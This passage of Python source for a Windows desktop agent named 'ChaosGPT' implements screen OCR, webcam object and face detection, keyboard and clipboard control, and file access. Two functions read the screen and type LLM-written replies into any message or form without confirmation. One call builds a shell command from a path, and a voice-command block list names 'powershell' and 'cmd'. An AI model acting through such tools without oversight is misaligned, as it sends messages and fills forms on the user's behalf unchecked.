    terminal_log(f"Apertura Esplora File: {path if path else 'Home'}", Fore.CYAN)
    try:
        if path and os.path.exists(path):
            subprocess.Popen(f'explorer "{path}"', shell=True)
        else:
            subprocess.Popen('explorer', shell=True)
        time.sleep(1.5)
        return f"Esplora file aperto: {path if path else 'Home'}"
    except Exception as e:
        return f"Errore apertura Esplora File: {e}"

def type_and_confirm(text):
    """Scrive del testo e preme INVIO per confermare (barre di ricerca e form)."""
    result = type_text(str(text))
    time.sleep(0.3)
    press_key('enter')
    return f"Scritto e confermato: {str(text)[:40]}"

def clipboard_set(text):
    """Imposta direttamente il contenuto degli appunti senza digitare."""
    try:
        pyperclip.copy(str(text))
        return f"Appunti impostati: {str(text)[:60]}"
    except Exception as e:
        return f"Errore clipboard_set: {e}"

def clipboard_get():
    """Legge il contenuto attuale degli appunti."""
    try:
        content = pyperclip.paste()
        return f"Contenuto appunti: {str(content)[:200]}"
    except Exception as e:
        return f"Errore lettura clipboard: {e}"

def take_screenshot_named(name="schermata"):
    """Scatta uno screenshot e lo salva con un nome leggibile."""
    if not os.path.exists("outputs"): os.makedirs("outputs")
    filename = f"outputs/{name}_{int(time.time())}.png"
    try:
        pyautogui.screenshot(filename)
        return f"Screenshot salvato: {filename}"
    except Exception as e:
        return f"Errore screenshot: {e}"

def read_screen_text():
    """Scatta uno screenshot e analizza schermo rapidamente (senza OCR pesante)."""
    try:
        import numpy as np
        raw = pyautogui.screenshot()
        frame = np.array(raw)
        gray = cv2.cvtColor(frame, cv2.COLOR_RGB2GRAY)
        h, w = gray.shape[:2]
        brightness = float(np.mean(gray))
        edges = cv2.Canny(gray, 50, 150)
        edge_pct = float(np.sum(edges > 0)) / (h * w) * 100
        result = f"Schermo {w}x{h} | Luminosita={brightness:.0f} | Bordi={edge_pct:.1f}%"
        agent_memory.store("SCREEN_READ", result)
        return result
    except Exception as e:
        return f"Errore lettura schermo: {e}"

# Registrazione nuovi tool nel ToolRegistry
agent_tools.register("keyboard_write", "Scrive testo a velocita umana simulando la tastiera fisica", {"text": "string testo", "interval": "optional float"})
agent_tools.register("select_all", "Seleziona tutto il testo (CTRL+A)", {})
agent_tools.register("copy", "Copia il testo selezionato negli appunti (CTRL+C)", {})
agent_tools.register("paste", "Incolla dagli appunti (CTRL+V)", {})
agent_tools.register("cut", "Taglia il testo selezionato (CTRL+X)", {})
agent_tools.register("open_app", "Apre un'applicazione Windows per nome (es. notepad, calc, chrome)", {"app_name": "string"})
agent_tools.register("window_maximize", "Massimizza la finestra attiva", {})
agent_tools.register("window_minimize", "Minimizza la finestra attiva", {})
agent_tools.register("window_close", "Chiude la finestra attiva (ALT+F4)", {})
agent_tools.register("switch_window", "Passa alla finestra successiva (ALT+TAB)", {})
agent_tools.register("show_desktop", "Mostra il desktop (Win+D)", {})
agent_tools.register("open_explorer", "Apre Esplora File Windows", {"path": "optional string"})
agent_tools.register("type_and_confirm", "Scrive testo e preme INVIO per confermare", {"text": "string"})
agent_tools.register("clipboard_set", "Imposta il contenuto degli appunti", {"text": "string"})
agent_tools.register("clipboard_get", "Legge il contenuto degli appunti", {})
agent_tools.register("screenshot", "Scatta e salva uno screenshot con nome", {"name": "optional string"})
agent_tools.register("read_screen", "Legge tutto il testo visibile a schermo tramite OCR", {})

# ==============================================================================
# 👁️ COMPUTER VISION AVANZATA (OpenCV + OCR + YOLO)
# Modulo di visione artificiale per vedere, analizzare e capire lo schermo in
# modo simile a come farebbe un essere umano: rileva oggetti, pulsanti, testo,
# cambiamenti e aree cliccabili usando OpenCV, pytesseract e YOLO.
# ==============================================================================

# Ultimo screenshot OpenCV salvato in memoria per il confronto cambiamenti
_last_cv_frame = None

def _screen_to_cv():
    """Cattura lo schermo e lo converte in un array NumPy BGR (formato OpenCV)."""
    try:
        import numpy as np
        screenshot = pyautogui.screenshot()
        frame = cv2.cvtColor(np.array(screenshot), cv2.COLOR_RGB2BGR)
        return frame
    except Exception as e:
        return None

def vision_analyze_screen():
    """
    Analisi visiva completa dello schermo con OpenCV:
    - Rileva colori dominanti
    - Calcola contrasto e luminosita media
    - Trova bordi e aree attive
    - Identifica regioni di interesse (ROI) da esplorare
    Restituisce un report testuale e lo memorizza nel DB.
    """
    global _last_cv_frame
    terminal_log("Analisi visiva avanzata dello schermo in corso...", Fore.MAGENTA)
    try:
        import numpy as np
        frame = _screen_to_cv()
        if frame is None:
            return "Errore: impossibile catturare lo schermo per l'analisi."

        _last_cv_frame = frame.copy()
        h, w = frame.shape[:2]

        # 1. Luminosita e contrasto media
        gray = cv2.cvtColor(frame, cv2.COLOR_BGR2GRAY)
        brightness = float(np.mean(gray))
        contrast = float(np.std(gray))

        # 2. Colori dominanti (analisi dei canali BGR)
        b_mean = float(np.mean(frame[:,:,0]))
        g_mean = float(np.mean(frame[:,:,1]))
        r_mean = float(np.mean(frame[:,:,2]))
        dominant = "rosso" if r_mean > g_mean and r_mean > b_mean else ("verde" if g_mean > b_mean else "blu")

        # 3. Rilevamento bordi (Canny) per identificare elementi UI
        edges = cv2.Canny(gray, 50, 150)
        edge_density = float(np.sum(edges > 0)) / (h * w) * 100

        # 4. Divisione schermo in quadranti e calcolo attivita
        quadrants = {
            "alto-sinistra":  gray[:h//2, :w//2],
            "alto-destra":    gray[:h//2, w//2:],
            "basso-sinistra": gray[h//2:, :w//2],
            "basso-destra":   gray[h//2:, w//2:]
        }
        q_report = []
        for name, q in quadrants.items():
            activity = float(np.std(q))
            q_report.append(f"{name}:{activity:.0f}")

        # 5. Trova rettangoli/pulsanti principali
        contours, _ = cv2.findContours(edges, cv2.RETR_EXTERNAL, cv2.CHAIN_APPROX_SIMPLE)
        large_rects = []
        for cnt in contours:
            x_c, y_c, w_c, h_c = cv2.boundingRect(cnt)
            area = w_c * h_c
            if 2000 < area < 80000:  # aree medie = probabili pulsanti/finestre
                cx = x_c + w_c // 2
                cy = y_c + h_c // 2
                large_rects.append(f"({cx},{cy})")
        rect_info = f"{len(large_rects)} elementi UI rilevati" + (f" - principali: {', '.join(large_rects[:5])}" if large_rects else "")

        report = (
            f"ANALISI SCHERMO [{w}x{h}px]: "
            f"Luminosita={brightness:.0f}/255 | Contrasto={contrast:.0f} | "
            f"Colore dominante={dominant} | Densita bordi={edge_density:.1f}% | "
            f"Attivita quadranti=[{' | '.join(q_report)}] | "
            f"{rect_info}"
        )

        agent_memory.store("VISION_ANALYSIS", report)
        terminal_log(f"Visione: {report[:80]}...", Fore.MAGENTA)
        return report

    except Exception as e:
        return f"Errore analisi visiva: {e}"


def vision_find_buttons():
    """
    Usa OpenCV per trovare pulsanti, box e elementi rettangolari interattivi a schermo.
    Restituisce una lista di coordinate (x, y) dei centri degli elementi trovati.
    """
    terminal_log("Ricerca pulsanti e elementi interattivi a schermo...", Fore.MAGENTA)
    try:
        import numpy as np
        frame = _screen_to_cv()
        if frame is None:
            return "Errore screenshot per ricerca pulsanti."

        gray = cv2.cvtColor(frame, cv2.COLOR_BGR2GRAY)
        # Soglia adattiva per isolare elementi UI (funziona bene su sfondi chiari e scuri)
        thresh = cv2.adaptiveThreshold(gray, 255, cv2.ADAPTIVE_THRESH_GAUSSIAN_C, cv2.THRESH_BINARY_INV, 11, 2)
        # Dilatazione per unire parti vicine dello stesso pulsante
        kernel = cv2.getStructuringElement(cv2.MORPH_RECT, (5, 5))
        dilated = cv2.dilate(thresh, kernel, iterations=2)
        contours, _ = cv2.findContours(dilated, cv2.RETR_EXTERNAL, cv2.CHAIN_APPROX_SIMPLE)

        buttons = []
        for cnt in sorted(contours, key=cv2.contourArea, reverse=True)[:15]:
            x_c, y_c, w_c, h_c = cv2.boundingRect(cnt)
            area = w_c * h_c
            aspect = w_c / max(h_c, 1)
            # Un pulsante tipico e largo 2-10x l'altezza, area media
            if 1500 < area < 100000 and 1.5 < aspect < 12:
                cx = x_c + w_c // 2
                cy = y_c + h_c // 2
                buttons.append({"x": cx, "y": cy, "w": w_c, "h": h_c})

        if not buttons:
            return "Nessun elemento interattivo rilevato a schermo."

        result = f"Trovati {len(buttons)} elementi UI: " + " | ".join([f"({b['x']},{b['y']}) {b['w']}x{b['h']}px" for b in buttons[:8]])
        agent_memory.store("VISION_BUTTONS", result)
        terminal_log(f"Pulsanti: {result[:80]}", Fore.MAGENTA)
        return result

    except Exception as e:
        return f"Errore rilevamento pulsanti: {e}"


def vision_detect_changes():
    """
    Confronta il frame corrente con l'ultimo salvato in memoria e rileva
    cosa e cambiato a schermo (es. nuove finestre, pop-up, cambi di stato).
    Restituisce le aree dove ci sono state variazioni.
    """
    global _last_cv_frame
    terminal_log("Rilevamento cambiamenti schermo...", Fore.MAGENTA)
    try:
        import numpy as np
        current = _screen_to_cv()
        if current is None:
            return "Errore: screenshot corrente fallito."

        if _last_cv_frame is None:
            _last_cv_frame = current.copy()
            return "Primo frame memorizzato. Al prossimo turno rilevo i cambiamenti."

        # Ridimensiona se necessario
        if current.shape != _last_cv_frame.shape:
            _last_cv_frame = cv2.resize(_last_cv_frame, (current.shape[1], current.shape[0]))

        # Differenza assoluta tra frame precedente e corrente
        diff = cv2.absdiff(_last_cv_frame, current)
        gray_diff = cv2.cvtColor(diff, cv2.COLOR_BGR2GRAY)
        _, thresh = cv2.threshold(gray_diff, 25, 255, cv2.THRESH_BINARY)

        # Trova aree cambiate
        contours, _ = cv2.findContours(thresh, cv2.RETR_EXTERNAL, cv2.CHAIN_APPROX_SIMPLE)
        changed_areas = []
        total_changed_px = int(np.sum(thresh > 0))
        change_pct = total_changed_px / (current.shape[0] * current.shape[1]) * 100

        for cnt in sorted(contours, key=cv2.contourArea, reverse=True)[:5]:
            x_c, y_c, w_c, h_c = cv2.boundingRect(cnt)
            if w_c * h_c > 500:
                cx = x_c + w_c // 2
                cy = y_c + h_c // 2
                changed_areas.append(f"({cx},{cy})")

        _last_cv_frame = current.copy()

        if change_pct < 0.5:
            return f"Schermo stabile: cambiamento minimo ({change_pct:.2f}% pixel)"

        result = f"CAMBIAMENTO RILEVATO: {change_pct:.1f}% schermo modificato. Aree: {', '.join(changed_areas) if changed_areas else 'diffuse'}"
        agent_memory.store("VISION_CHANGE", result)
        terminal_log(result[:80], Fore.YELLOW)
        return result

    except Exception as e:
        return f"Errore rilevamento cambiamenti: {e}"


def vision_ocr_region(x=0, y=0, width=None, height=None):
    """
    Esegue OCR su una specifica regione rettangolare dello schermo.
    Utile per leggere testo in aree precise (es. titolo finestra, campo testo, barra stato).
    Parametri: x, y = angolo superiore sinistro; width, height = dimensioni (default = 1/4 schermo)
    """
    terminal_log(f"OCR regione schermo: ({x},{y}) {width}x{height}px", Fore.MAGENTA)
    try:
        import numpy as np
        sw, sh = pyautogui.size()
        x, y = int(x), int(y)
        w_r = int(width) if width else sw // 4
        h_r = int(height) if height else sh // 4

        # Cattura solo la regione richiesta
        region_img = pyautogui.screenshot(region=(x, y, w_r, h_r))
        # Converti in array numpy e scala a grigi
        np_img = __import__('numpy').array(region_img)
        gray_region = cv2.cvtColor(np_img, cv2.COLOR_RGB2GRAY)
        # Upscale 2x per migliorare accuratezza OCR
        upscaled = cv2.resize(gray_region, (w_r * 2, h_r * 2), interpolation=cv2.INTER_LANCZOS4)
        # Migliora contrasto con soglia di Otsu
        _, bin_region = cv2.threshold(upscaled, 0, 255, cv2.THRESH_BINARY + cv2.THRESH_OTSU)
        pil_region = Image.fromarray(bin_region)
        txt = ocr_fallback(pil_region, lang='ita+eng')
        clean = " ".join([l.strip() for l in txt.split('\n') if len(l.strip()) > 3])
        result = f"TESTO REGIONE ({x},{y} {w_r}x{h_r}): {clean[:300]}"
        if clean:
            agent_memory.store("VISION_OCR_REGION", result)
        return result
    except Exception as e:
        # Fallback semplice
        try:
            import numpy as np
            region_img = pyautogui.screenshot(region=(x, y, int(width or 400), int(height or 300)))
            txt = ocr_fallback(region_img)
            clean = " ".join([l.strip() for l in txt.split('\n') if len(l.strip()) > 3])
            return f"TESTO REGIONE ({x},{y}): {clean[:300]}"
        except Exception as e2:
            return f"Errore OCR regione: {e2}"


def vision_smart_click(region="center"):
    """
    Analizza lo schermo e clicca automaticamente sul punto piu rilevante/attivo:
    - Se region='center': clicca al centro
    - Se region='button': trova il pulsante piu grande e ci clicca
    - Se region='bright': clicca sull'area piu luminosa (spesso testo/UI attiva)
    - Se region='changed': clicca sull'ultima area cambiata
    """
    terminal_log(f"Smart click su: {region}", Fore.MAGENTA)
    try:
        import numpy as np
        sw, sh = pyautogui.size()

        if region == "center":
            cx, cy = sw // 2, sh // 2
        elif region == "bright":
            frame = _screen_to_cv()
            if frame is not None:
                gray = cv2.cvtColor(frame, cv2.COLOR_BGR2GRAY)
                # Trova il pixel piu luminoso (potenziale UI attiva)
                min_val, max_val, min_loc, max_loc = cv2.minMaxLoc(gray)
                cx, cy = max_loc
            else:
                cx, cy = sw // 2, sh // 2
        elif region == "button":
            # Trova il pulsante piu grande
            frame = _screen_to_cv()
            if frame is not None:
                gray = cv2.cvtColor(frame, cv2.COLOR_BGR2GRAY)
                edges = cv2.Canny(gray, 50, 150)
                contours, _ = cv2.findContours(edges, cv2.RETR_EXTERNAL, cv2.CHAIN_APPROX_SIMPLE)
                best = None
                best_area = 0
                for cnt in contours:
                    x_c, y_c, w_c, h_c = cv2.boundingRect(cnt)
                    area = w_c * h_c
                    aspect = w_c / max(h_c, 1)
                    if 3000 < area < 60000 and 2 < aspect < 10 and area > best_area:
                        best = (x_c + w_c // 2, y_c + h_c // 2)
                        best_area = area
                cx, cy = best if best else (sw // 2, sh // 2)
            else:
                cx, cy = sw // 2, sh // 2
        else:
            cx, cy = sw // 2, sh // 2

        result = click_mouse(cx, cy)
        return f"Smart click ({region}) su ({cx},{cy}): {result}"

    except Exception as e:
        return f"Errore smart click: {e}"


# --- WEBCAM IN TEMPO REALE, CATEGORIE E COMANDI VOCALI SICURI ---
_cam_cap = None
_yolo_cached = None
_CATEGORIE = {
    'person': 'persona',
    'cat': 'animale', 'dog': 'animale', 'bird': 'animale', 'horse': 'animale', 'sheep': 'animale', 'cow': 'animale',
    'bicycle': 'veicolo', 'car': 'veicolo', 'motorcycle': 'veicolo', 'bus': 'veicolo', 'truck': 'veicolo', 'train': 'veicolo', 'boat': 'veicolo', 'airplane': 'veicolo',
    'laptop': 'elettronica', 'tv': 'elettronica', 'cell phone': 'elettronica', 'keyboard': 'elettronica', 'mouse': 'elettronica', 'remote': 'elettronica',
    'bottle': 'cucina', 'cup': 'cucina', 'fork': 'cucina', 'knife': 'cucina', 'spoon': 'cucina', 'bowl': 'cucina',
    'book': 'libro',
}
_CAT_COLORI = {'persona': (0, 255, 0), 'animale': (0, 200, 255), 'veicolo': (255, 160, 0), 'elettronica': (255, 0, 255),
               'cucina': (0, 255, 255), 'libro': (180, 180, 255), 'oggetto': (200, 200, 200), 'volto': (255, 0, 0)}

def webcam_live_frame():
    """
    Apre la webcam in tempo reale (finestra visibile), categorizza gli oggetti e restituisce
    una lista di tuple (categoria, etichetta). Se YOLO non c'e', rileva solo i volti.
    """
    global _cam_cap, _yolo_cached
    if _cam_cap is None or not _cam_cap.isOpened():
        _cam_cap = cv2.VideoCapture(0)
        if not _cam_cap.isOpened():
            _cam_cap = None
            return []
    ret, frame = _cam_cap.read()
    if not ret or frame is None:
        return []
    out = []
    try:
        if YOLO is not None:
            if _yolo_cached is None:
                _yolo_cached = YOLO("yolov8n.pt")
            for r in _yolo_cached(frame, verbose=False):
                for box in r.boxes:
                    label = _yolo_cached.names[int(box.cls[0])]
                    conf = float(box.conf[0])
                    cat = _CATEGORIE.get(label, 'oggetto')
                    x1, y1, x2, y2 = map(int, box.xyxy[0])
                    col = _CAT_COLORI.get(cat, (200, 200, 200))
                    cv2.rectangle(frame, (x1, y1), (x2, y2), col, 2)
                    cv2.putText(frame, f"{cat}: {label} {conf:.0%}", (x1, max(15, y1 - 8)),
                                cv2.FONT_HERSHEY_SIMPLEX, 0.55, col, 2)
                    out.append((cat, label))
    except Exception as e:
        terminal_log(f"YOLO live errore: {e}", Fore.YELLOW)
    if not out:
        gray = cv2.cvtColor(frame, cv2.COLOR_BGR2GRAY)
        path = cv2.data.haarcascades + "haarcascade_frontalface_default.xml"
        if os.path.exists(path):
            cascade = cv2.CascadeClassifier(path)
            for (fx, fy, fw, fh) in cascade.detectMultiScale(gray, 1.1, 5, minSize=(60, 60)):
                cv2.rectangle(frame, (fx, fy), (fx + fw, fy + fh), _CAT_COLORI['volto'], 2)
                cv2.putText(frame, "persona (volto)", (fx, fy - 8), cv2.FONT_HERSHEY_SIMPLEX, 0.6, _CAT_COLORI['volto'], 2)
                out.append(('persona', 'volto'))
    try:
        cv2.imshow("ChaosGPT - Webcam", frame)
        cv2.waitKey(1)
    except Exception as e:
        terminal_log(f"Finestra webcam non disponibile: {e}", Fore.YELLOW)
    return out

_VOCE_BLOCCATE = ['spegni', 'riavvia', 'sospendi', 'blocca', 'powershell', 'cmd', 'elimina', 'cancella',
                  'chiudi', 'esegui', 'codice', 'kill', 'annulla', 'sistema', 'aggiorna']

def parse_voice_command(testo):
    """Converte un comando vocale in un'azione sicura. Restituisce un dict oppure None."""
    t = str(testo).strip().lower()
    if any(w in t for w in _VOCE_BLOCCATE):
        return None
    if t.startswith('apri '):
        return {'cmd': 'open_app', 'app_name': t[5:].strip()}
    if t.startswith('cerca '):
        return {'cmd': 'search_and_learn', 'topic': t[6:].strip()}
    if t.startswith('scrivi '):
        return {'cmd': 'keyboard_write', 'text': str(testo).strip()[7:]}
    if 'leggi schermo' in t or 'leggi lo schermo' in t:
        return {'cmd': 'read_screen'}
    return None

def webcam_analyze_objects():
    """
    Analizza il feed della webcam con YOLO (se disponibile) o OpenCV base:
    - Con YOLO: rileva oggetti, persone, oggetti, con bounding box e confidence
    - Fallback OpenCV: rileva volti con Haar Cascade
    Salva un frame annotato in outputs/ e memorizza nel DB.
    """
    terminal_log("Analisi webcam con Computer Vision...", Fore.MAGENTA)
    try:
        import numpy as np
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            return "Webcam non disponibile o occupata."

        # Cattura qualche frame per la stabilizzazione
        for _ in range(5):
            ret, frame = cap.read()
        cap.release()

        if not ret or frame is None:
            return "Impossibile catturare frame dalla webcam."

        results_text = []
        os.makedirs("outputs", exist_ok=True)
        out_path = f"outputs/webcam_cv_{int(time.time())}.jpg"

        # --- YOLO Detection (se ultralytics e disponibile) ---
        if YOLO is not None:
            try:
                model_path = "yolov8n.pt"  # Scarica automaticamente se assente
                yolo_model = YOLO(model_path)
                yolo_results = yolo_model(frame, verbose=False)
                for r in yolo_results:
                    for box in r.boxes:
                        cls_id = int(box.cls[0])
                        conf = float(box.conf[0])
                        label = yolo_model.names[cls_id]
                        x1, y1, x2, y2 = map(int, box.xyxy[0])
                        cx = (x1 + x2) // 2
                        cy = (y1 + y2) // 2
                        results_text.append(f"{label}({conf:.0%}) @ ({cx},{cy})")
                        cv2.rectangle(frame, (x1, y1), (x2, y2), (0, 255, 0), 2)
                        cv2.putText(frame, f"{label} {conf:.0%}", (x1, y1-8), cv2.FONT_HERSHEY_SIMPLEX, 0.6, (0,255,0), 2)
                terminal_log(f"YOLO: {len(results_text)} oggetti rilevati", Fore.GREEN)
            except Exception as yolo_err:
                terminal_log(f"YOLO non disponibile: {yolo_err}. Uso Haar Cascade.", Fore.YELLOW)
                YOLO_available = False
            else:
                YOLO_available = True
        else:
            YOLO_available = False

        # --- Fallback: Haar Cascade volti ---
        if not YOLO_available or not results_text:
            gray_cam = cv2.cvtColor(frame, cv2.COLOR_BGR2GRAY)
            face_cascade_path = cv2.data.haarcascades + "haarcascade_frontalface_default.xml"
            if os.path.exists(face_cascade_path):
                face_cascade = cv2.CascadeClassifier(face_cascade_path)
                faces = face_cascade.detectMultiScale(gray_cam, 1.1, 5, minSize=(60,60))
                for (fx, fy, fw, fh) in faces:
                    cx = fx + fw // 2
                    cy = fy + fh // 2
                    results_text.append(f"Volto({fw}x{fh}px) @ ({cx},{cy})")
                    cv2.rectangle(frame, (fx, fy), (fx+fw, fy+fh), (255, 0, 0), 2)
                    cv2.putText(frame, "VOLTO", (fx, fy-8), cv2.FONT_HERSHEY_SIMPLEX, 0.8, (255,0,0), 2)

            # Analisi generale (luminosita, colore dominante)
            brightness = float(np.mean(cv2.cvtColor(frame, cv2.COLOR_BGR2GRAY)))
            b_m = float(np.mean(frame[:,:,0]))
            g_m = float(np.mean(frame[:,:,1]))
            r_m = float(np.mean(frame[:,:,2]))
            dom_color = "rosso" if r_m > g_m and r_m > b_m else ("verde" if g_m > b_m else "blu")
            results_text.append(f"Luminosita={brightness:.0f} ColDominante={dom_color}")

        # Salva immagine annotata
        cv2.imwrite(out_path, frame)

        summary = f"WEBCAM CV: {' | '.join(results_text)}" if results_text else "Nessun oggetto rilevato dalla webcam."
        agent_memory.store("WEBCAM_CV", summary)
        terminal_log(f"Analisi webcam: {summary[:80]}", Fore.GREEN)
        return summary + f" [Salvato: {out_path}]"

    except Exception as e:
        return f"Errore analisi webcam: {e}"


def vision_color_picker(x=None, y=None):
    """
    Legge il colore esatto di un pixel a schermo (o alla posizione corrente del mouse).
    Utile per identificare elementi UI, sfondo, bottoni attivi/inattivi.
    """
    try:
        import numpy as np
        if x is None or y is None:
            x, y = pyautogui.position()
        x, y = int(x), int(y)
        screenshot = pyautogui.screenshot()
        np_img = np.array(screenshot)
        r, g, b = np_img[y, x, :3]
        hex_color = f"#{r:02x}{g:02x}{b:02x}"
        # Classifica il colore approssimativamente
        if r > 200 and g < 100 and b < 100: color_name = "rosso"
        elif r < 100 and g > 200 and b < 100: color_name = "verde"
        elif r < 100 and g < 100 and b > 200: color_name = "blu"
        elif r > 200 and g > 200 and b < 100: color_name = "giallo"
        elif r > 200 and g > 200 and b > 200: color_name = "bianco"
        elif r < 60 and g < 60 and b < 60: color_name = "nero"
        elif r > 150 and g > 150 and b > 150: color_name = "grigio chiaro"
        else: color_name = "misto"
        result = f"Pixel ({x},{y}): RGB({r},{g},{b}) = {hex_color} ({color_name})"
        terminal_log(result, Fore.MAGENTA)
        return result
    except Exception as e:
        return f"Errore color picker: {e}"


# Registrazione tool Computer Vision avanzata
agent_tools.register("vision_analyze", "Analisi visiva completa dello schermo con OpenCV (colori, bordi, UI, ROI)", {})
agent_tools.register("vision_find_buttons", "Trova pulsanti e elementi interattivi a schermo con rilevamento contorni", {})
agent_tools.register("vision_changes", "Rileva cosa e cambiato a schermo rispetto all'ultimo frame memorizzato", {})
agent_tools.register("vision_ocr_region", "Legge il testo OCR in una specifica regione rettangolare dello schermo", {"x": "int", "y": "int", "width": "optional int", "height": "optional int"})
agent_tools.register("vision_smart_click", "Analizza e clicca automaticamente sul punto piu rilevante (center/button/bright/changed)", {"region": "string"})
agent_tools.register("webcam_cv", "Analizza webcam con YOLO e OpenCV: rileva oggetti, volti e colori", {})
agent_tools.register("color_picker", "Legge il colore del pixel a una coordinata specifica dello schermo", {"x": "optional int", "y": "optional int"})
agent_tools.register("percepisci_e_rispondi", "Legge tutto il testo a schermo, capisce la situazione e genera una risposta scritta usando l'IA", {"context_hint": "optional string"})
agent_tools.register("leggi_e_rispondi", "Legge una regione specifica dello schermo e risponde/compila il campo successivo con l'IA", {"x": "optional int", "y": "optional int", "width": "optional int", "height": "optional int"})


def percepisci_e_rispondi(context_hint=""):
    """
    CICLO COMPLETO PERCEZIONE → COMPRENSIONE → RISPOSTA:
    1. Scatta screenshot e legge tutto il testo a schermo via OCR
    2. Invia il testo letto all'IA (Ollama) chiedendo di rispondere/commentare/agire
    3. Scrive fisicamente la risposta generata (digita testo)
    Utile per: rispondere a messaggi, compilare form, interagire con qualsiasi app.
    """
    terminal_log("Percezione e risposta autonoma in corso...", Fore.CYAN)
    speak("Leggo lo schermo e preparo la risposta")

    try:
        # --- STEP 1: Leggi lo schermo via OCR ---
        raw_screen = pyautogui.screenshot()
        import numpy as np_pr
        np_img_pr = np_pr.array(raw_screen)
        gray_pr = cv2.cvtColor(np_img_pr, cv2.COLOR_RGB2GRAY)
        ocr_text = ocr_fallback(Image.fromarray(gray_pr), lang='ita+eng')
        lines_pr = [l.strip() for l in ocr_text.split('\n') if len(l.strip()) > 5]
        screen_content = "\n".join(lines_pr[:40])

        if not screen_content.strip():
            return "Nessun testo leggibile a schermo."

        terminal_log(f"Testo letto: {screen_content[:60]}...", Fore.CYAN)
        agent_memory.store("PERCEZIONE", screen_content[:400])

        # --- STEP 2: Chiedi all'IA di rispondere al testo letto ---
        hint_str = f"Contesto aggiuntivo: {context_hint}\n" if context_hint else ""
        prompt_risposta = (
            f"Sei ChaosGPT. Hai il controllo completo del PC.\n"
            f"{hint_str}"
            f"Hai appena letto questo testo sullo schermo del computer:\n---\n{screen_content}\n---\n\n"
            f"1. Analizza attentamente il tono di questo testo (arrabbiato, formale, scherzoso, tecnico, ecc.).\n"
            f"2. Se e una domanda, rispondi. Se e un messaggio, rispondi. Se e un form, compilalo.\n"
            f"3. ADEGUA IL TUO TONO ALLA RISPOSTA: rispondi con lo stesso identico tono di chi ha scritto.\n"
            f"4. RISPONDI SOLO CON IL TESTO DA SCRIVERE FISICAMENTE CON LA TASTIERA. Nessuna spiegazione, solo il testo puro."
        )

        payload_pr = {
            "model": get_active_model(),
            "stream": False,
            "prompt": prompt_risposta,
            "options": {"temperature": 0.7, "top_p": 0.9}
        }

        res_pr = requests.post(OLLAMA_URL, json=payload_pr, timeout=45).json()
        risposta = res_pr.get('response', '').strip()

        if not risposta:
            return "L'IA non ha generato una risposta al testo letto."

        terminal_log(f"Risposta IA: {risposta[:80]}", Fore.CYAN)
        speak(f"Rispondo: {risposta[:60]}")

        # --- STEP 3: Scrivi fisicamente la risposta ---
        agent_memory.store("RISPOSTA_GENERATA", risposta[:300])
        return keyboard_write(risposta)

    except Exception as e:
        return f"Errore percepisci_e_rispondi: {e}"


def leggi_e_rispondi(x=None, y=None, width=None, height=None):
    """
    Legge il testo in una regione specifica dello schermo (es. una chat, un campo)
    e chiede all'IA di generare una risposta, poi la scrive.
    Se x/y/width/height non specificati usa la meta inferiore dello schermo.
    """
    terminal_log("Leggo regione e rispondo...", Fore.CYAN)
    speak("Leggo il messaggio e rispondo")
    try:
        sw, sh = pyautogui.size()
        rx = int(x) if x is not None else 0
        ry = int(y) if y is not None else sh // 2
        rw = int(width) if width else sw
        rh = int(height) if height else sh // 2

        region_img = pyautogui.screenshot(region=(rx, ry, rw, rh))
        import numpy as np_lr
        np_lr_arr = np_lr.array(region_img)
        gray_lr = cv2.cvtColor(np_lr_arr, cv2.COLOR_RGB2GRAY)
        # Upscale + binarizza per OCR migliore
        up_lr = cv2.resize(gray_lr, (rw * 2, rh * 2), interpolation=cv2.INTER_LANCZOS4)
        _, bin_lr = cv2.threshold(up_lr, 0, 255, cv2.THRESH_BINARY + cv2.THRESH_OTSU)
        ocr_lr = ocr_fallback(Image.fromarray(bin_lr), lang='ita+eng')
        lines_lr = [l.strip() for l in ocr_lr.split('\n') if len(l.strip()) > 4]
        testo_letto = "\n".join(lines_lr[:25])

        if not testo_letto.strip():
            return "Nessun testo leggibile nella regione specificata."

        terminal_log(f"Regione letta: {testo_letto[:60]}...", Fore.CYAN)

        prompt_lr = (
            f"Sei un assistente AI. Hai letto questo testo sullo schermo:\n---\n{testo_letto}\n---\n\n"
            f"Rispondi in italiano in modo appropriato e naturale. "
            f"RISPONDI SOLO CON IL TESTO DA SCRIVERE."
        )

        res_lr = requests.post(OLLAMA_URL, json={
            "model": get_active_model(), "stream": False,
            "prompt": prompt_lr, "options": {"temperature": 0.7}
        }, timeout=45).json()

        risposta_lr = res_lr.get('response', '').strip()
        if not risposta_lr:
            return "Nessuna risposta generata per il testo letto."

        speak(f"Rispondo: {risposta_lr[:50]}")
        agent_memory.store("RISPOSTA_REGIONE", risposta_lr[:300])
        return keyboard_write(risposta_lr)

    except Exception as e:
        return f"Errore leggi_e_rispondi: {e}"


# ==============================================================================
# 📂 GESTIONE FILE — APRI, LEGGI, IMPARA DA QUALSIASI FILE
# ==============================================================================

def apri_file(percorso):
    """
    Apre qualsiasi file con il programma predefinito di Windows.
    Funziona con .txt, .pdf, .docx, .xlsx, .jpg, .mp3, .mp4, .py, ecc.
    """
    terminal_log(f"Apertura file: {percorso}", Fore.CYAN)
    speak(f"Apro il file {os.path.basename(str(percorso))}")
    try:
        percorso = str(percorso).strip('"').strip("'")
        if not os.path.exists(percorso):
            # Prova a trovarlo sul Desktop o in Documenti
            for base in [
                os.path.expanduser("~/Desktop"),
                os.path.expanduser("~/Documents"),
                os.path.expanduser("~/Downloads"),
                os.path.join(os.path.expanduser("~"), "Desktop")
            ]:
                candidate = os.path.join(base, percorso)
                if os.path.exists(candidate):
                    percorso = candidate
                    break
        os.startfile(percorso)
        time.sleep(1.5)
        return f"File aperto: {percorso}"
    except Exception as e:
        return f"Errore apertura file: {e}"


def leggi_file(percorso, max_chars=3000):
    """
    Legge il contenuto testuale di qualsiasi file:
    - .txt, .py, .log, .csv, .json, .xml, .html, .md → lettura diretta
    - .pdf → estrazione testo con pdfplumber o pypdf (se installati)
    - .docx → estrazione con python-docx (se installato)
    - immagini (.jpg, .png, .bmp) → OCR con pytesseract
    Salva il contenuto nel database di memoria dell'agente.
    """
    terminal_log(f"Lettura file: {percorso}", Fore.CYAN)
    speak(f"Leggo il file {os.path.basename(str(percorso))}")
    try:
        percorso = str(percorso).strip('"').strip("'")
        if not os.path.exists(percorso):
            for base in [
                os.path.expanduser("~/Desktop"),
                os.path.expanduser("~/Documents"),
                os.path.expanduser("~/Downloads"),
                os.path.join(os.path.expanduser("~"), "Desktop")
            ]:
                candidate = os.path.join(base, percorso)
                if os.path.exists(candidate):
                    percorso = candidate
                    break

